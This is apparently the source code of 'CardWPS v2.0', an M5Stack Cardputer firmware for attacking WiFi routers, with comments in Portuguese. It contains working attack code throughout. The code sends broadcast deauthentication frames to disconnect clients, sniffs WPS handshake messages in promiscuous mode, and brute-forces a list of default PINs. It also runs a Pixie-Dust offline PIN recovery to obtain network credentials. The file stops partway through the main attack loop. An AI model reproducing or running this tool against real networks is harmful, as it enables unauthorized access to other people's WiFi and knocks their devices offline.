/**
 * 
 * CaardWPS v2.0 - Pixie-Dust + NULL PIN Attack com captura real EAP
 * 
 * M5Stack Cardputer - Modo promíscuo para sniffing de handshake WPS
 */

#include <M5Cardputer.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wps.h>
#include <vector>
#include <algorithm>
#include <cstring>
#include <esp_system.h>
#include <mbedtls/sha256.h>
#include "pixiewps_esp.h"

// ============================================================================
// Constantes
// ============================================================================
#define WPS_TIMEOUT_MS      30000
#define WPS_MAX_TRIES       3
#define MAX_NETWORKS        100
#define VISIBLE_LINES       7
#define MAX_CAPTURED_PKTS   50
#define SNAP_LEN            2324

#define ETHERTYPE_EAPOL     0x888E

#define WPS_MSG_M1          0x04
#define WPS_MSG_M2          0x05
#define WPS_MSG_M3          0x06
#define WPS_MSG_M4          0x07
#define WPS_MSG_M5          0x08
#define WPS_MSG_M6          0x09
#define WPS_MSG_M7          0x0A
#define WPS_MSG_M8          0x0B

// Deauth: forcamos clientes associados a reconectar para que o AP/enrollee
// troque o handshake WPS (M1-M3) enquanto escutamos em modo promiscuo.
#define DEAUTH_FRAME_LEN    26
#define DEAUTH_BURST        8
#define MAX_CLIENTS         16

const uint64_t NULL_PINS[] = {
    0x00000000, 0x12345670, 0x00000001,
    0x11111111, 0x22222222, 0x33333333,
    0x44444444, 0x55555555, 0x66666666,
    0x77777777, 0x88888888, 0x99999999,
    0x01234567, 0x12345678, 0x87654321,
};
const int NULL_PINS_COUNT = sizeof(NULL_PINS) / sizeof(NULL_PINS[0]);

// ============================================================================
// Estruturas
// ============================================================================
struct WifiNetwork {
    char     ssid[33];
    uint8_t  bssid[6];
    int8_t   rssi;
    uint8_t  channel;
    bool     wps;
    uint8_t  authmode;
};

struct WPSHandshake {
    uint8_t pke[192];
    uint8_t pkr[192];
    uint8_t e_hash1[32];
    uint8_t e_hash2[32];
    uint8_t r_hash1[32];
    uint8_t r_hash2[32];
    uint8_t e_s1_enc[16];
    uint8_t e_s2_enc[16];
    uint8_t r_s1_enc[16];
    uint8_t r_s2_enc[16];
    uint8_t auth_key[32];       // <-- CORRIGIDO: campo adicionado
    uint8_t e_nonce[16];        // E-Nonce (M1)
    uint8_t r_nonce[16];        // R-Nonce (M2)
    uint8_t e_bssid[6];         // Enrollee BSSID (M1)
    bool has_e_nonce;
    bool has_r_nonce;
    bool has_m1;
    bool has_m2;
    bool has_m3;
    bool has_m4;
    bool has_m5;
    bool has_m6;
    bool has_m7;
    bool valid;
};

struct CapturedPacket {
    uint8_t data[SNAP_LEN];
    uint16_t length;
    uint32_t timestamp;
};

// ============================================================================
// Globais
// ============================================================================
static std::vector<WifiNetwork> g_networks;
static int      g_selected       = 0;
static int      g_scroll         = 0;
static bool     g_scanning       = false;
static bool     g_scanPending    = false;
static bool     g_attacking      = false;
static int      g_wpsTries       = 0;
static int      g_nullPinIdx     = 0;
static bool     g_nullPinPhase   = false;
static bool     g_pixiePhase     = false;
static bool     g_sniffing       = false;
static char     g_status[128]    = "ENTER:scan  ;:cima  .:baixo  R:scan";
static char     g_result[256]    = "";
static uint32_t g_attackStart   = 0;
static WPSHandshake g_handshake;
static bool     g_wpsSuccess     = false;
static char     g_wpsPassword[64] = "";
static uint8_t  g_targetBssid[6];
static uint8_t  g_targetChannel = 0;

static CapturedPacket g_capturedPackets[MAX_CAPTURED_PKTS];
static volatile int g_packetCount = 0;
static volatile bool g_stopSniffing = false;
static bool g_wpsCallbacksRegistered = false;
static volatile bool g_wpsAttemptDone = false;

// ============================================================================
// Teclado: acesso seguro
// ============================================================================
// Na M5Cardputer, a tecla ENTER NAO entra em keys.word (a lib seta apenas
// keys.enter e faz 'continue' antes do push_back), e isChange() tambem
// dispara ao SOLTAR a tecla, quando keysState() ja foi resetado e word esta
// vazio. Ler keys.word[0] sem checar empty() e comportamento indefinido e
// era executado em todo Enter/release. Nunca indexe word diretamente.
static inline char firstKeyChar(const Keyboard_Class::KeysState& keys) {
    return keys.word.empty() ? '\0' : keys.word[0];
}

static inline bool cancelPressed(const Keyboard_Class::KeysState& keys) {
    return firstKeyChar(keys) == ';';
}

// ============================================================================
// Desenho da tela
// ============================================================================
static void drawScreen() {
    M5Cardputer.Display.fillScreen(TFT_BLACK);
    M5Cardputer.Display.setTextSize(1);

    M5Cardputer.Display.setTextColor(TFT_CYAN, TFT_BLACK);
    M5Cardputer.Display.setCursor(0, 0);
    M5Cardputer.Display.println("=== CardWPS v2.0 ===");

    M5Cardputer.Display.setTextColor(TFT_WHITE, TFT_BLACK);
    M5Cardputer.Display.setCursor(0, 10);
    M5Cardputer.Display.println(g_status);

    if (g_result[0]) {
        M5Cardputer.Display.setTextColor(TFT_GREEN, TFT_BLACK);
        M5Cardputer.Display.setCursor(0, 20);
        M5Cardputer.Display.println(g_result);
    }

    int sepY = g_result[0] ? 30 : 20;
    M5Cardputer.Display.drawFastHLine(0, sepY, 240, TFT_DARKGREY);

    if (g_scanning) {
        M5Cardputer.Display.setCursor(0, sepY + 4);
        M5Cardputer.Display.setTextColor(TFT_YELLOW, TFT_BLACK);
        M5Cardputer.Display.println("Escaneando...");
    } else if (g_networks.empty()) {
        M5Cardputer.Display.setCursor(0, sepY + 4);
        M5Cardputer.Display.setTextColor(TFT_YELLOW, TFT_BLACK);
        M5Cardputer.Display.println("ENTER para escanear");
    } else {
        // Uma linha por rede, 12px de altura (fonte=8px + 4px de respiro).
        // Antes eram 2 linhas por rede a 8px: os nomes ficavam colados e
        // SSIDs longos quebravam por cima da linha seguinte.
        const int rowH = 12;
        const int listTop = sepY + 4;
        const int listBottom = 106;  // reserva p/ detalhe do selecionado
        int maxRows = (listBottom - listTop) / rowH;
        if (maxRows > VISIBLE_LINES) maxRows = VISIBLE_LINES;
        int end = std::min(g_scroll + maxRows, (int)g_networks.size());
        int y = listTop;

        for (int i = g_scroll; i < end; i++) {
            bool isSel = (i == g_selected);

            if (isSel) {
                M5Cardputer.Display.fillRect(0, y - 1, 240, rowH, TFT_GREEN);
                M5Cardputer.Display.setTextColor(TFT_BLACK, TFT_GREEN);
            } else if (g_networks[i].wps) {
                M5Cardputer.Display.setTextColor(TFT_WHITE, TFT_BLACK);
            } else {
                M5Cardputer.Display.setTextColor(TFT_DARKGREY, TFT_BLACK);
            }

            // SSID truncado em 18 chars: a linha inteira cabe em 240px
            // (40 colunas) sem quebrar por cima da proxima rede.
            char ssidShort[19];
            strlcpy(ssidShort, g_networks[i].ssid, sizeof(ssidShort));

            char line[41];
            snprintf(line, sizeof(line), "%c%-18s %c ch%-2d %4d",
                     isSel ? '>' : ' ', ssidShort,
                     g_networks[i].wps ? 'W' : ' ',
                     g_networks[i].channel, g_networks[i].rssi);
            M5Cardputer.Display.setCursor(0, y);
            M5Cardputer.Display.print(line);
            y += rowH;
        }

        // Detalhe completo apenas da rede selecionada
        if (g_selected >= 0 && g_selected < (int)g_networks.size()) {
            const WifiNetwork& sel = g_networks[g_selected];
            char detail[41];
            snprintf(detail, sizeof(detail),
                     "%02X:%02X:%02X:%02X:%02X:%02X ch%d %ddBm",
                     sel.bssid[0], sel.bssid[1], sel.bssid[2],
                     sel.bssid[3], sel.bssid[4], sel.bssid[5],
                     sel.channel, sel.rssi);
            M5Cardputer.Display.setTextColor(TFT_CYAN, TFT_BLACK);
            M5Cardputer.Display.setCursor(0, 112);
            M5Cardputer.Display.print(detail);
        }
    }

    M5Cardputer.Display.setTextColor(TFT_DARKGREY, TFT_BLACK);
    M5Cardputer.Display.setCursor(0, 125);
    M5Cardputer.Display.print(";:cima .:baixo ENT:atk R:scan");
}

// ============================================================================
// Escaneamento
// ============================================================================
static void scanNetworks() {
    if (g_scanPending || g_scanning) {
        Serial.println("[SCAN] Scan ja em andamento, ignorando");
        return;
    }
    Serial.println("[SCAN] Iniciando scan...");
    g_networks.clear();
    g_selected = 0;
    g_scroll = 0;
    g_scanning = true;
    g_scanPending = true;
    g_result[0] = 0;
    snprintf(g_status, sizeof(g_status), "Escaneando...");
    drawScreen();

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false, true);
    delay(200);

    WiFi.scanNetworks(true, false, false, 250);
}

static void finishNetworkScan(int n) {
    g_scanPending = false;
    g_scanning = false;
    Serial.printf("[SCAN] Encontradas %d redes\n", n);

    if (n <= 0) {
        snprintf(g_status, sizeof(g_status), "Nenhuma rede encontrada");
        drawScreen();
        WiFi.scanDelete();
        return;
    }

    for (int i = 0; i < n && (int)g_networks.size() < MAX_NETWORKS; i++) {
        WifiNetwork net;
        memset(&net, 0, sizeof(net));
        String ssid = WiFi.SSID(i);
        if (ssid.length() == 0) continue;

        strlcpy(net.ssid, ssid.c_str(), sizeof(net.ssid));
        memcpy(net.bssid, WiFi.BSSID(i), 6);
        net.rssi     = WiFi.RSSI(i);
        net.channel  = WiFi.channel(i);
        net.authmode = WiFi.encryptionType(i);
        net.wps = (net.authmode != WIFI_AUTH_OPEN);

        bool dup = false;
        for (auto& existing : g_networks) {
            if (memcmp(existing.bssid, net.bssid, 6) == 0) {
                dup = true;
                if (net.rssi > existing.rssi) existing.rssi = net.rssi;
                break;
            }
        }
        if (!dup) g_networks.push_back(net);
    }

    std::sort(g_networks.begin(), g_networks.end(),
              [](const WifiNetwork& a, const WifiNetwork& b) {
                  if (a.wps != b.wps) return a.wps > b.wps;
                  return a.rssi > b.rssi;
              });

    int wpsCount = 0;
    for (auto& net : g_networks)
        if (net.wps) wpsCount++;

    snprintf(g_status, sizeof(g_status), "%d redes (%d WPS)",
             (int)g_networks.size(), wpsCount);
    drawScreen();
    WiFi.scanDelete();
    Serial.printf("[SCAN] Finalizado: %d redes, %d WPS\n", (int)g_networks.size(), wpsCount);
}

// ============================================================================
// Sniffer
// ============================================================================
static void IRAM_ATTR snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (g_stopSniffing || g_packetCount >= MAX_CAPTURED_PKTS) return;

    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint16_t len = pkt->rx_ctrl.sig_len;

    if (len > SNAP_LEN) len = SNAP_LEN;

    int idx = g_packetCount;
    memcpy(g_capturedPackets[idx].data, pkt->payload, len);
    g_capturedPackets[idx].length = len;
    g_capturedPackets[idx].timestamp = millis();
    g_packetCount++;
}

struct ieee80211_hdr {
    uint8_t  frame_ctrl[2];
    uint8_t  duration[2];
    uint8_t  addr1[6];
    uint8_t  addr2[6];
    uint8_t  addr3[6];
    uint8_t  seq_ctrl[2];
};

struct llc_snap_hdr {
    uint8_t  dsap;
    uint8_t  ssap;
    uint8_t  ctrl;
    uint8_t  oui[3];
    uint8_t  ethertype[2];
};

static bool extractWpsAttribute(const uint8_t* data, int dataLen,
                                uint16_t attrType, uint8_t* output, int maxLen) {
    int offset = 0;
    while (offset < dataLen - 4) {
        uint16_t type = (data[offset] << 8) | data[offset + 1];
        uint16_t len  = (data[offset + 2] << 8) | data[offset + 3];

        if (offset + 4 + len > dataLen) break;

        if (type == attrType) {
            int copyLen = (len < maxLen) ? len : maxLen;
            memcpy(output, data + offset + 4, copyLen);
            return true;
        }

        offset += 4 + len;
    }
    return false;
}

static void processCapturedPacket(const CapturedPacket& pkt, WPSHandshake* hs) {
    if (pkt.length < sizeof(ieee80211_hdr) + sizeof(llc_snap_hdr)) return;

    const uint8_t* payload = pkt.data;
    int payloadLen = pkt.length;

    uint8_t frameType = payload[0] & 0x0C;
    if (frameType != 0x08) return;

    const ieee80211_hdr* hdr = (const ieee80211_hdr*)payload;

    if (memcmp(hdr->addr3, g_targetBssid, 6) != 0) return;

    int offset = sizeof(ieee80211_hdr);

    const llc_snap_hdr* llc = (const llc_snap_hdr*)(payload + offset);
    if (llc->dsap != 0xAA || llc->ssap != 0xAA || llc->ctrl != 0x03) return;

    uint16_t ethertype = (llc->ethertype[0] << 8) | llc->ethertype[1];
    if (ethertype != ETHERTYPE_EAPOL) return;

    offset += sizeof(llc_snap_hdr);

    if (offset + 4 > payloadLen) return;

    uint8_t eapolType = payload[offset + 1];
    if (eapolType != 0x00) return;

    uint16_t eapLen = (payload[offset + 2] << 8) | payload[offset + 3];
    offset += 4;

    if (offset + eapLen > payloadLen) return;

    if (offset + 5 > payloadLen) return;

    uint8_t eapType = payload[offset + 4];
    if (eapType != 254) return;

    offset += 5;

    if (offset + 4 > payloadLen) return;

    uint8_t wpsOpCode = payload[offset];
    offset += 4;

    int wpsDataLen = payloadLen - offset;
    if (wpsDataLen <= 0) return;

    const uint8_t* wpsData = payload + offset;

    switch (wpsOpCode) {
                case WPS_MSG_M1:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1032, hs->pke, 192)) {
                hs->has_m1 = true;
                Serial.println("[SNIFF] M1: PKe extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1026, hs->e_nonce, 16)) {
                hs->has_e_nonce = true;
                Serial.println("[SNIFF] M1: E-Nonce extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1023, hs->e_bssid, 6)) {
                Serial.println("[SNIFF] M1: BSSID extraido");
            }
            break;
        case WPS_MSG_M2:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1032, hs->pkr, 192)) {
                hs->has_m2 = true;
                Serial.println("[SNIFF] M2: PKr extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1027, hs->r_nonce, 16)) {
                hs->has_r_nonce = true;
                Serial.println("[SNIFF] M2: R-Nonce extraido");
            }
            break;
        case WPS_MSG_M3:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1014, hs->e_hash1, 32)) {
                Serial.println("[SNIFF] M3: E-Hash1 extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x1015, hs->e_hash2, 32)) {
                hs->has_m3 = true;
                Serial.println("[SNIFF] M3: E-Hash2 extraido");
            }
            break;
        case WPS_MSG_M4:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103C, hs->r_hash1, 32)) {
                Serial.println("[SNIFF] M4: R-Hash1 extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103D, hs->r_hash2, 32)) {
                Serial.println("[SNIFF] M4: R-Hash2 extraido");
            }
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103B, hs->r_s1_enc, 16)) {
                hs->has_m4 = true;
                Serial.println("[SNIFF] M4: R-S1 extraido");
            }
            break;
        case WPS_MSG_M5:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103A, hs->e_s1_enc, 16)) {
                hs->has_m5 = true;
                Serial.println("[SNIFF] M5: E-S1 extraido");
            }
            break;
        case WPS_MSG_M6:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103E, hs->r_s2_enc, 16)) {
                hs->has_m6 = true;
                Serial.println("[SNIFF] M6: R-S2 extraido");
            }
            break;
        case WPS_MSG_M7:
            if (extractWpsAttribute(wpsData, wpsDataLen, 0x103F, hs->e_s2_enc, 16)) {
                hs->has_m7 = true;
                Serial.println("[SNIFF] M7: E-S2 extraido");
            }
            break;
        default:
            break;
    }
}

/* Envia um frame de deauth (802.11 management) para forcar clientes do AP
 * a reconectarem, gerando o handshake WPS (M1-M3) que o sniffer captura.
 * Suporta deauth broadcast (dst=FF:FF:...) e dirigido (dst=cliente). */
static void sendDeauth(const uint8_t* bssid, const uint8_t* dst) {
    uint8_t frame[DEAUTH_FRAME_LEN];
    memset(frame, 0, sizeof(frame));

    frame[0] = 0xC0;                 // frame control: management, deauth
    frame[1] = 0x00;
    frame[2] = 0x3A;                 // duration
    frame[3] = 0x01;

    memcpy(&frame[4],  dst,   6);    // addr1 = destino
    memcpy(&frame[10], bssid, 6);    // addr2 = BSSID (fonte)
    memcpy(&frame[16], bssid, 6);    // addr3 = BSSID
    frame[22] = 0x01;                // reason code = 1 (unspecified)
    frame[23] = 0x00;
    frame[24] = 0x07;                // sequence control
    frame[25] = 0x00;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, DEAUTH_FRAME_LEN, false);
    if (err != ESP_OK) {
        Serial.printf("[DEAUTH] tx falhou: %d\n", (int)err);
    }
}

/* Deauth broadcast (FF) para o AP alvo: derruba todos os clientes associados
 * de uma vez e os faz reconectar. */
static void sendDeauthBroadcast(const uint8_t* bssid) {
    static const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    for (int i = 0; i < DEAUTH_BURST; i++) {
        sendDeauth(bssid, bcast);
        delay(20);
    }
    Serial.println("[DEAUTH] Broadcast enviado");
}

static void startSniffer(uint8_t channel) {
    Serial.printf("[SNIFF] Iniciando no canal %d\n", channel);

    g_packetCount = 0;
    g_stopSniffing = false;
    g_sniffing = true;

    // NAO usar WiFi.mode(WIFI_MODE_NULL): ele para e desinicializa o driver
    // WiFi, e as chamadas esp_wifi_* seguintes (set_channel/promiscuous/WPS)
    // passam a operar sobre um driver morto. Mantem o driver STA iniciado.
    WiFi.disconnect(false, false);
    WiFi.mode(WIFI_STA);
    esp_err_t err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) Serial.printf("[SNIFF] set_channel falhou: %d\n", (int)err);
    err = esp_wifi_set_promiscuous(true);
    if (err != ESP_OK) Serial.printf("[SNIFF] set_promiscuous falhou: %d\n", (int)err);
    esp_wifi_set_promiscuous_rx_cb(&snifferCallback);

        // Captura DATA (EAPOL/WPS) + MANAGEMENT (deauth/assoc), para enxergar
    // a reconexao dos clientes apos o deauth.
    wifi_promiscuous_filter_t filter;
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA |
                         WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filter);

    Serial.println("[SNIFF] Modo promiscuo ativado");
}

static void stopSniffer() {
    g_stopSniffing = true;
    if (g_sniffing) {
        esp_wifi_set_promiscuous(false);
    }
    g_sniffing = false;
    Serial.printf("[SNIFF] Parado. %d pacotes capturados\n", g_packetCount);
}

static void processAllCapturedPackets(WPSHandshake* hs) {
    memset(hs, 0, sizeof(WPSHandshake));

    int count = g_packetCount;
    Serial.printf("[SNIFF] Processando %d pacotes...\n", count);

    for (int i = 0; i < count; i++) {
        processCapturedPacket(g_capturedPackets[i], hs);
    }

    hs->valid = hs->has_m1 && hs->has_m2 && hs->has_m3;

    Serial.printf("[SNIFF] Handshake valido: %s (M1:%d M2:%d M3:%d M4:%d M5:%d M6:%d M7:%d)\n",
                  hs->valid ? "SIM" : "NAO",
                  hs->has_m1, hs->has_m2, hs->has_m3,
                  hs->has_m4, hs->has_m5, hs->has_m6, hs->has_m7);
}

// ============================================================================
// Callback WPS
// ============================================================================
static void wpsCallback(WiFiEvent_t event, WiFiEventInfo_t info) {
    switch (event) {
        case ARDUINO_EVENT_WPS_ER_SUCCESS:
            Serial.println("[WPS] SUCESSO!");
            g_wpsAttemptDone = true;
            g_wpsSuccess = true;
            g_attacking = false;
            g_nullPinPhase = false;
            g_pixiePhase = false;
            esp_wifi_wps_disable();
            snprintf(g_result, sizeof(g_result), "SUCESSO! Credenciais obtidas");
            snprintf(g_status, sizeof(g_status), "WPS concluido com sucesso!");
            break;

        case ARDUINO_EVENT_WPS_ER_FAILED:
            Serial.println("[WPS] Falhou");
            g_wpsAttemptDone = true;
            g_wpsTries++;
            g_wpsSuccess = false;
            if (g_wpsTries >= WPS_MAX_TRIES) {
                snprintf(g_status, sizeof(g_status), "WPS falhou (%d tentativas)", WPS_MAX_TRIES);
                g_attacking = false;
                g_nullPinPhase = false;
                g_pixiePhase = false;
                esp_wifi_wps_disable();
            } else {
                snprintf(g_status, sizeof(g_status), "WPS falhou (%d/%d), retry...",
                         g_wpsTries, WPS_MAX_TRIES);
            }
            break;

        case ARDUINO_EVENT_WPS_ER_TIMEOUT:
            Serial.println("[WPS] Timeout");
            g_wpsAttemptDone = true;
            g_wpsTries++;
            g_wpsSuccess = false;
            if (g_wpsTries >= WPS_MAX_TRIES) {
                snprintf(g_status, sizeof(g_status), "WPS timeout (%d tentativas)", WPS_MAX_TRIES);
                g_attacking = false;
                g_nullPinPhase = false;
                g_pixiePhase = false;
                esp_wifi_wps_disable();
            } else {
                snprintf(g_status, sizeof(g_status), "WPS timeout (%d/%d), retry...",
                         g_wpsTries, WPS_MAX_TRIES);
            }
            break;

        default:
            break;
    }
}

static void registerWpsCallbacks() {
    // WiFi.onEvent ACUMULA handlers: registrar a cada tentativa (14+ vezes)
    // fazia o mesmo callback disparar N vezes por evento. Registra uma vez.
    if (g_wpsCallbacksRegistered) return;
    g_wpsCallbacksRegistered = true;
    WiFi.onEvent(wpsCallback, ARDUINO_EVENT_WPS_ER_SUCCESS);
    WiFi.onEvent(wpsCallback, ARDUINO_EVENT_WPS_ER_FAILED);
    WiFi.onEvent(wpsCallback, ARDUINO_EVENT_WPS_ER_TIMEOUT);
    WiFi.onEvent(wpsCallback, ARDUINO_EVENT_WPS_ER_PIN);
    WiFi.onEvent(wpsCallback, ARDUINO_EVENT_WPS_ER_PBC_OVERLAP);
}

// ============================================================================
// Ataque NULL PIN
// ============================================================================
static bool tryNullPin(const WifiNetwork& target, uint64_t pin) {
    Serial.printf("[NULL PIN] Tentando PIN %08llX no canal %d\n", pin, target.channel);

    g_wpsSuccess = false;
    g_wpsAttemptDone = false;
    g_wpsTries = 0;

    esp_wifi_set_channel(target.channel, WIFI_SECOND_CHAN_NONE);
    delay(100);

    registerWpsCallbacks();

    esp_wps_config_t wps_config;
    memset(&wps_config, 0, sizeof(wps_config));
    wps_config.wps_type = WPS_TYPE_PIN;
    strcpy(wps_config.factory_info.manufacturer, "ESP32");
    strcpy(wps_config.factory_info.model_name, "ESP32");
    strcpy(wps_config.factory_info.model_number, "ESP32");
    strcpy(wps_config.factory_info.device_name, "ESP32 STATION");

    esp_wifi_wps_enable(&wps_config);
    esp_wifi_wps_start(WPS_TIMEOUT_MS);

    // Espera orientada a evento: sai assim que o WPS responde
    // (sucesso/falha/timeout), com teto de 15s. Antes a tela ficava
    // congelada os 15s inteiros de cada PIN, parecendo travamento.
    const unsigned long kPinWaitMs = 15000;
    unsigned long start = millis();
    unsigned long lastDraw = 0;
    while (millis() - start < kPinWaitMs) {
        M5Cardputer.update();
        if (g_wpsSuccess) return true;
        if (g_wpsAttemptDone) break;
        if (!g_attacking) {
            esp_wifi_wps_disable();
            return false;
        }
        if (M5Cardputer.Keyboard.isChange()) {
            Keyboard_Class::KeysState keys = M5Cardputer.Keyboard.keysState();
            if (keys.enter || cancelPressed(keys)) {
                g_attacking = false;
                esp_wifi_wps_disable();
                return false;
            }
        }
        if (millis() - lastDraw >= 500) {
            lastDraw = millis();
            unsigned long remain = kPinWaitMs - (millis() - start);
            char pinStr[9];
            snprintf(pinStr, sizeof(pinStr), "%08llX",
                     (unsigned long long)pin);
            snprintf(g_status, sizeof(g_status), "NULL PIN %d/%d: %s (%lus) ;:sair",
                     g_nullPinIdx + 1, NULL_PINS_COUNT, pinStr,
                     (unsigned)((remain + 999) / 1000));
            drawScreen();
        }
        delay(10);
    }

    esp_wifi_wps_disable();
    return g_wpsSuccess;
}

// ============================================================================
// Pixie-Dust: HMAC-SHA256 usando API mbedtls/sha256.h
// ============================================================================

// HMAC-SHA256 implementado manualmente com mbedtls_sha256
static void hmacSha256(const uint8_t* key, size_t keyLen,
                       const uint8_t* data, size_t dataLen,
                       uint8_t* output) {
    uint8_t key_block[64];
    uint8_t o_key_pad[64];
    uint8_t i_key_pad[64];

    memset(key_block, 0, 64);
    if (keyLen > 64) {
        mbedtls_sha256(key, keyLen, key_block, 0);
    } else {
        memcpy(key_block, key, keyLen);
    }

    for (int i = 0; i < 64; i++) {
        o_key_pad[i] = key_block[i] ^ 0x5C;
        i_key_pad[i] = key_block[i] ^ 0x36;
    }

    // Inner hash: SHA256(i_key_pad || data)
    mbedtls_sha256_context ctx;
    mbedtls_sha256_init(&ctx);
    mbedtls_sha256_starts(&ctx, 0);
    mbedtls_sha256_update(&ctx, i_key_pad, 64);
    mbedtls_sha256_update(&ctx, data, dataLen);
    uint8_t inner_hash[32];
    mbedtls_sha256_finish(&ctx, inner_hash);
    mbedtls_sha256_free(&ctx);

    // Outer hash: SHA256(o_key_pad || inner_hash)
    mbedtls_sha256_init(&ctx);
    mbedtls_sha256_starts(&ctx, 0);
    mbedtls_sha256_update(&ctx, o_key_pad, 64);
    mbedtls_sha256_update(&ctx, inner_hash, 32);
    mbedtls_sha256_finish(&ctx, output);
    mbedtls_sha256_free(&ctx);
}

// Deriva AuthKey
static void deriveAuthKey(const uint8_t* dh_secret, size_t dh_len,
                          uint32_t psk1, uint32_t psk2,
                          const uint8_t* pke, const uint8_t* pkr,
                          uint8_t* auth_key) {
    const char* kdk_label = "Wi-Fi Easy and Secure Key Derivation";
    size_t buf_size = 192 + 192 + strlen(kdk_label);
    uint8_t* kdk_buf = (uint8_t*)malloc(buf_size);
    memcpy(kdk_buf, pke, 192);
    memcpy(kdk_buf + 192, pkr, 192);
    memcpy(kdk_buf + 384, kdk_label, strlen(kdk_label));

    uint8_t kdk[32];
    hmacSha256(dh_secret, dh_len, kdk_buf, buf_size, kdk);
    free(kdk_buf);

    const char* auth_label = "Wi-Fi Easy and Secure Authentication Key";
    uint8_t psk_buf[8 + strlen(auth_label)];
    psk_buf[0] = (psk1 >> 24) & 0xFF;
    psk_buf[1] = (psk1 >> 16) & 0xFF;
    psk_buf[2] = (psk1 >> 8) & 0xFF;
    psk_buf[3] = psk1 & 0xFF;
    psk_buf[4] = (psk2 >> 24) & 0xFF;
    psk_buf[5] = (psk2 >> 16) & 0xFF;
    psk_buf[6] = (psk2 >> 8) & 0xFF;
    psk_buf[7] = psk2 & 0xFF;
    memcpy(psk_buf + 8, auth_label, strlen(auth_label));

    hmacSha256(kdk, 32, psk_buf, 8 + strlen(auth_label), auth_key);
}

// E-Hash1 = HMAC-SHA256(AuthKey, E-S1 || PSK1 || PKe || PKr)
static void computeEHash1(const uint8_t* auth_key,
                          const uint8_t* e_s1, uint32_t psk1,
                          const uint8_t* pke, const uint8_t* pkr,
                          uint8_t* e_hash1) {
    uint8_t buf[16 + 4 + 192 + 192];
    memcpy(buf, e_s1, 16);
    buf[16] = (psk1 >> 24) & 0xFF;
    buf[17] = (psk1 >> 16) & 0xFF;
    buf[18] = (psk1 >> 8) & 0xFF;
    buf[19] = psk1 & 0xFF;
    memcpy(buf + 20, pke, 192);
    memcpy(buf + 212, pkr, 192);
    hmacSha256(auth_key, 32, buf, sizeof(buf), e_hash1);
}

// E-Hash2 = HMAC-SHA256(AuthKey, E-S2 || PSK2 || PKe || PKr)
static void computeEHash2(const uint8_t* auth_key,
                          const uint8_t* e_s2, uint32_t psk2,
                          const uint8_t* pke, const uint8_t* pkr,
                          uint8_t* e_hash2) {
    uint8_t buf[16 + 4 + 192 + 192];
    memcpy(buf, e_s2, 16);
    buf[16] = (psk2 >> 24) & 0xFF;
    buf[17] = (psk2 >> 16) & 0xFF;
    buf[18] = (psk2 >> 8) & 0xFF;
    buf[19] = psk2 & 0xFF;
    memcpy(buf + 20, pke, 192);
    memcpy(buf + 212, pkr, 192);
    hmacSha256(auth_key, 32, buf, sizeof(buf), e_hash2);
}

// Pixie-Dust: recupera PIN usando o algoritmo real do pixiewps
static bool pixieDustRecoverPin(WPSHandshake* hs, uint64_t* recovered_pin) {
    if (!hs->valid) {
        Serial.println("[PIXIE] Handshake invalido, abortando");
        return false;
    }
    if (!hs->has_e_nonce) {
        Serial.println("[PIXIE] E-Nonce ausente no M1, abortando");
        return false;
    }

    Serial.println("[PIXIE] Iniciando recuperacao de PIN (algoritmo pixiewps)...");

    PwpInput in;
    memset(&in, 0, sizeof(in));
    in.pke = hs->pke;
    in.pkr = hs->pkr;
    in.e_hash1 = hs->e_hash1;
    in.e_hash2 = hs->e_hash2;
    in.e_nonce = hs->e_nonce;
    in.r_nonce = hs->has_r_nonce ? hs->r_nonce : NULL;
    in.e_bssid = hs->e_bssid;
    // authkey: se o campo estiver preenchido, usa; senao deixa derivar
    bool has_ak = false;
    for (int i = 0; i < 32; i++) {
        if (hs->auth_key[i] != 0) { has_ak = true; break; }
    }
        in.authkey = has_ak ? hs->auth_key : NULL;
    // O modulo detecta chaves DH pequenas pelo formato do PKr
    in.small_dh_keys = false;

    PwpResult res;
    if (pixiewps_crack(&in, &res) && res.found) {
        Serial.printf("[PIXIE] Modo %d, PIN recuperado: %s\n", res.mode, res.pin);
        *recovered_pin = strtoull(res.pin, NULL, 10);
        return true;
    }

    Serial.println("[PIXIE] PIN nao recuperado");
    return false;
}

// ============================================================================
// Ataque principal
// ============================================================================
static void attackWps(const WifiNetwork& target) {
    Serial.printf("[ATAQUE] Iniciando em %s\n", target.ssid);

    g_attacking = true;
    g_wpsTries = 0;
    g_nullPinIdx = 0;
    g_nullPinPhase = true;
    g_pixiePhase = false;
    g_result[0] = 0;
    g_attackStart = millis();
    g_wpsSuccess = false;

    // Salva BSSID e canal do alvo para o sniffer
    memcpy(g_targetBssid, target.bssid, 6);
    g_targetChannel = target.channel;

    snprintf(g_status, sizeof(g_status), "Fase 1: NULL PIN em %s...", target.ssid);
    drawScreen();

    // Fase 1: NULL PIN Attack
    for (int i = 0; i < NULL_PINS_COUNT && g_attacking && g_nullPinPhase; i++) {
        g_nullPinIdx = i;
        char pinStr[9];
        snprintf(pinStr, sizeof(pinStr), "%08llX", NULL_PINS[i]);
        snprintf(g_status, sizeof(g_status), "NULL PIN %d/%d: %s", i+1, NULL_PINS_COUNT, pinStr);
        drawScreen();

        if (tryNullPin(target, NULL_PINS[i])) {
            drawScreen();
            return;
        }

        M5Cardputer.update();
        if (M5Cardputer.Keyboard.isChange()) {
